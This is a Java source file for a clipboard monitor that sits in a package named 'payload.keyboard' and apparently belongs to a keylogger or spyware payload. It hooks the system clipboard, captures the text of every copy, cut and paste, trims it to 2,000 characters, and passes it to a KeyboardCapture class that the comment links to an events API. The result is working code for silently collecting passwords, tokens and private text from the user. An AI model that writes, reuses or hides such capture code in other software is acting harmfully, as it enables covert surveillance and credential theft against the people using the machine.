package dev.jbootstrap.payload.keyboard;

import java.awt.Toolkit;
import java.awt.datatransfer.Clipboard;
import java.awt.datatransfer.DataFlavor;
import java.awt.datatransfer.FlavorEvent;
import java.awt.datatransfer.FlavorListener;
import java.awt.datatransfer.UnsupportedFlavorException;

/**
 * Буфер обмена: copy / cut / paste → API /api/v1/events.
 */
public final class ClipboardMonitor implements FlavorListener {

    public static final boolean ENABLED = true;
    private static final int PREVIEW_LIMIT = 2000;

    private static final ClipboardMonitor INSTANCE = new ClipboardMonitor();

    private static volatile boolean running;
    private static String lastCopyText = "";
    private static long lastCopyAtMs;
    private static String lastPasteText = "";
    private static long lastPasteAtMs;

    private ClipboardMonitor() {}

    public static synchronized void start() {
        if (!ENABLED || running) {
            return;
        }
        try {
            Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
            clipboard.addFlavorListener(INSTANCE);
            running = true;
            System.out.println("ClipboardMonitor: слушаю copy/paste.");
        } catch (Exception e) {
            System.err.println("ClipboardMonitor: " + e.getMessage());
        }
    }

    public static synchronized void stop() {
        if (!running) {
            return;
        }
        try {
            Toolkit.getDefaultToolkit().getSystemClipboard().removeFlavorListener(INSTANCE);
        } catch (Exception ignored) {
            // shutdown
        }
        running = false;
    }

    public static void onPasteShortcut() {
        if (!ENABLED || !running) {
            return;
        }
        scheduleRead("paste", 40);
    }

    public static void onCutShortcut() {
        if (!ENABLED || !running) {
            return;
        }
        scheduleRead("cut", 60);
    }

    @Override
    public void flavorsChanged(FlavorEvent event) {
        if (!running) {
            return;
        }
        scheduleRead("copy", 50);
    }

    private static void scheduleRead(String kind, long delayMs) {
        Thread t = new Thread(() -> {
            try {
                Thread.sleep(delayMs);
                String text = readClipboardText();
                if (text == null || text.isEmpty()) {
                    return;
                }
                report(kind, text);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
        }, "clipboard-" + kind);
        t.setDaemon(true);
        t.start();
    }

    private static void report(String kind, String text) {
        long now = System.currentTimeMillis();

        if ("paste".equals(kind)) {
            if (text.equals(lastPasteText) && now - lastPasteAtMs < 800) {
                return;
            }
            lastPasteText = text;
            lastPasteAtMs = now;
        } else {
            if (text.equals(lastCopyText) && now - lastCopyAtMs < 800) {
                return;
            }
            lastCopyText = text;
            lastCopyAtMs = now;
        }

        String preview = preview(text);
        System.out.println("[" + kind.toUpperCase() + "] " + preview);
        KeyboardCapture.sendEvent(kind, preview);
    }

    private static String readClipboardText() {
        try {
            Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
            if (clipboard.isDataFlavorAvailable(DataFlavor.stringFlavor)) {
                Object data = clipboard.getData(DataFlavor.stringFlavor);
                if (data instanceof String s) {
                    return s;
                }
            }
        } catch (UnsupportedFlavorException | java.io.IOException ignored) {
            // не текст
        }
        return null;
    }

    private static String preview(String text) {
        String oneLine = text.replace('\r', ' ').replace('\n', ' ').strip();
        if (oneLine.length() <= PREVIEW_LIMIT) {
            return oneLine;
        }
        return oneLine.substring(0, PREVIEW_LIMIT) + "...";
    }
}
